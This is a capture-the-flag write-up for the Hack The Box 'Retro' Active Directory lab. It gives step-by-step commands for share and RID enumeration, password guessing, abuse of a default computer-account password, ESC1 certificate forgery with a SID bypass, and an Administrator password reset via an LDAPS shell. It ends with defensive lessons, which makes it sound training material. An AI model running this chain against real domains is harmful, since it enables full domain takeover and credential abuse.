# HTB: Retro

**Difficulty:** Medium
**OS:** Windows (Active Directory)
**IP:** 10.129.234.44
**Domain:** retro.vl
**DC Hostname:** DC.retro.vl (Windows Server 2022)

## Synopsis

Retro is a Windows Domain Controller built around two separate
"leftover" weaknesses that chain together: a shared training account
whose password is its own username, and a pre-created computer account
that was never joined to a real machine and still carries its
predictable default password. That machine account turns out to be
eligible to enroll for a misconfigured ("ESC1") certificate template,
which is enough to forge a certificate claiming to be Administrator and
fully compromise the domain — even after hitting a strong-certificate-
mapping check and a DC that doesn't support PKINIT along the way.

## Recon

### Nmap

\`\`\`bash
nmap --min-rate=5000 -T4 -oN recon/nmap/quick.txt 10.129.234.44
sudo nmap -p- -T4 -oN recon/nmap/allports.txt 10.129.234.44
\`\`\`

Standard Domain Controller port profile: DNS (53), Kerberos (88), msrpc
(135), netbios-ssn (139), LDAP (389, `retro.vl`), SMB (445, signing
required, SMBv1 disabled), kpasswd (464), LDAPS (636), Global Catalog
LDAP (3268/3269), RDP (3389, NLA/CredSSP required), ADWS (9389), and a
handful of high ephemeral RPC ports. Hostname: `DC`.

\`\`\`bash
echo "10.129.234.44 DC.retro.vl retro.vl" | sudo tee -a /etc/hosts
\`\`\`

## Foothold: a shared training account

SMB allows anonymous/guest access to shares:

\`\`\`bash
netexec smb 10.129.234.44 -u 'anonymous' -p '' --shares
\`\`\`

Two non-default shares stand out: `Notes` (no guest read) and
`Trainees` (guest READ). `Trainees` contains a note from "The Admins"
complaining about having bundled every trainee into **one shared
account** instead of resetting individual passwords.

LDAP anonymous bind is disabled (`In order to perform this operation a
successful bind must be completed on the connection`), so usernames
were pulled instead via RID cycling over the SMB/RPC null session:

\`\`\`bash
impacket-lookupsid anonymous@10.129.234.44 -no-pass
\`\`\`

This reveals, among others: `trainee`, `jburley`, `tblack`, and a
pre-created computer account `BANKING$`. Kerberos pre-auth validation
(`kerbrute userenum`) confirms all of these exist but none are
AS-REP roastable.

Given the note's tone, a small targeted password guess against the
`trainee` account succeeds immediately:

\`\`\`bash
netexec smb 10.129.234.44 -u 'trainee' -p wordlist.txt
# [+] retro.vl\trainee:trainee
\`\`\`

## Enumeration as trainee

Authenticated, the `Notes` share is now readable and contains the
`user.txt` flag plus a second note (from "James" to "Thomas") about
cleaning up "the pre created computer account... older than me" —
pointing straight at `BANKING$`.

A pre-created computer account that has never actually joined a
machine keeps Windows' default initial password: the account name,
lowercased, without the trailing `$`. For `BANKING$`, that's `banking`.

\`\`\`bash
netexec smb 10.129.234.44 -u 'BANKING$' -p 'banking'
# STATUS_NOLOGON_WORKSTATION_TRUST_ACCOUNT
\`\`\`

This status does **not** mean the password is wrong — computer/trust
accounts simply aren't allowed a normal SMB interactive logon. Kerberos
confirms the credential is valid once the local clock is synced to the
DC (Kerberos requires clocks within ~5 minutes):

\`\`\`bash
sudo ntpdate -u 10.129.234.44
impacket-getTGT retro.vl/'BANKING$':banking -dc-ip 10.129.234.44
# [*] Saving ticket in BANKING$.ccache
\`\`\`

## AD CS: ESC1 via the pre-created computer account

\`\`\`bash
certipy-ad find -u 'trainee@retro.vl' -p 'trainee' -dc-ip 10.129.234.44 -vulnerable -stdout
\`\`\`

The `RetroClients` template is enabled, allows the enrollee to supply
the certificate's subject, and grants the Client Authentication EKU
(classic **ESC1**). Its enrollment rights are restricted to Domain
Admins, Enterprise Admins, and — critically — **Domain Computers**,
which `BANKING$` belongs to by default as a computer account.

Requesting the certificate (the template enforces a 4096-bit minimum
key length):

\`\`\`bash
export KRB5CCNAME=BANKING\$.ccache
certipy-ad req -k -no-pass -dc-ip 10.129.234.44 -dc-host DC.retro.vl \\
  -target DC.retro.vl -ca retro-DC-CA -template RetroClients \\
  -upn administrator@retro.vl -key-size 4096
\`\`\`

The DC enforces strong certificate mapping, so a certificate with only
a UPN in the SAN is rejected (`Object SID mismatch`). The fix is to
embed the target's object SID directly in the request, using the
domain SID recovered earlier plus Administrator's well-known RID
(`500`):

\`\`\`bash
certipy-ad req -k -no-pass -dc-ip 10.129.234.44 -dc-host DC.retro.vl \\
  -target DC.retro.vl -ca retro-DC-CA -template RetroClients \\
  -upn administrator@retro.vl \\
  -sid S-1-5-21-2983547755-698260136-4283918172-500 -key-size 4096
\`\`\`

## PKINIT unsupported — pivoting to Schannel

Using the certificate to request a TGT directly fails:

\`\`\`
KDC_ERR_PADATA_TYPE_NOSUPP (KDC has no support for padata type)
\`\`\`

This means the DC's own certificate lacks the Smart Card Logon EKU
needed to service PKINIT requests — it doesn't mean the forged
certificate is invalid. Certipy's `-ldap-shell` authenticates over
LDAPS/Schannel with the certificate instead of requesting a Kerberos
ticket, sidestepping PKINIT entirely:

\`\`\`bash
certipy-ad auth -pfx administrator.pfx -dc-ip 10.129.234.44 -ldap-shell
# [*] Authenticated to '10.129.234.44' as: 'u:RETRO\Administrator'
\`\`\`

From the authenticated LDAP shell, the Administrator password is reset
directly:

\`\`\`
change_password administrator 'NewP@ssw0rd123!'
\`\`\`

\`\`\`bash
netexec smb 10.129.234.44 -u administrator -p 'NewP@ssw0rd123!'
# (Pwn3d!)
impacket-psexec administrator:'NewP@ssw0rd123!'@10.129.234.44
\`\`\`

`root.txt` captured from the Administrator's desktop.

## Summary of the chain

1. Anonymous/guest SMB → `Trainees` share note hints at one shared
   training account
2. RID cycling (LDAP anonymous bind disabled, so via SMB/RPC instead)
   → full username list, including pre-created `BANKING$`
3. Small password guess against `trainee` (username == password) →
   `Notes` share now readable → `user.txt` + clue about the pre-created
   computer account
4. Pre-created computer account default password convention
   (lowercased name, no `$`) → valid `BANKING$` credential, confirmed
   via Kerberos TGT once clock skew was fixed
5. `BANKING$`'s Domain Computers membership → eligible to enroll for
   the ESC1-vulnerable `RetroClients` template → forged certificate for
   Administrator, with an explicit SID to satisfy strong certificate
   mapping
6. DC doesn't support PKINIT → Certipy's `-ldap-shell` (Schannel)
   authenticates with the certificate anyway → reset Administrator's
   password directly → full domain compromise → `root.txt`

## Lessons learned

- A single shared account for a group of users (here, "trainees") is a
  password-guessing gift — the username is usually the first guess.
- Pre-created computer accounts keep a well-known default password
  until the real machine actually joins and rotates it; a forgotten
  one is a live credential sitting in the domain indefinitely.
- `STATUS_NOLOGON_WORKSTATION_TRUST_ACCOUNT` on SMB is not a "wrong
  password" signal for a machine account — verify separately via
  Kerberos before concluding a guessed computer-account password is
  invalid.
- ESC1's danger isn't limited to templates open to "Domain Users" —
  "Domain Computers" is just as exploitable once any computer account
  (including a pre-created, never-joined one) is reachable.
- Strong certificate mapping can be satisfied by explicitly embedding
  the target's SID in the certificate request when the template allows
  enrollee-supplied subjects — it's a bypass, not a hard stop.
- A DC that doesn't support PKINIT doesn't make a forged certificate
  useless — Schannel-based LDAP authentication (`-ldap-shell`) is a
  reliable fallback to turn the same certificate into a real session.
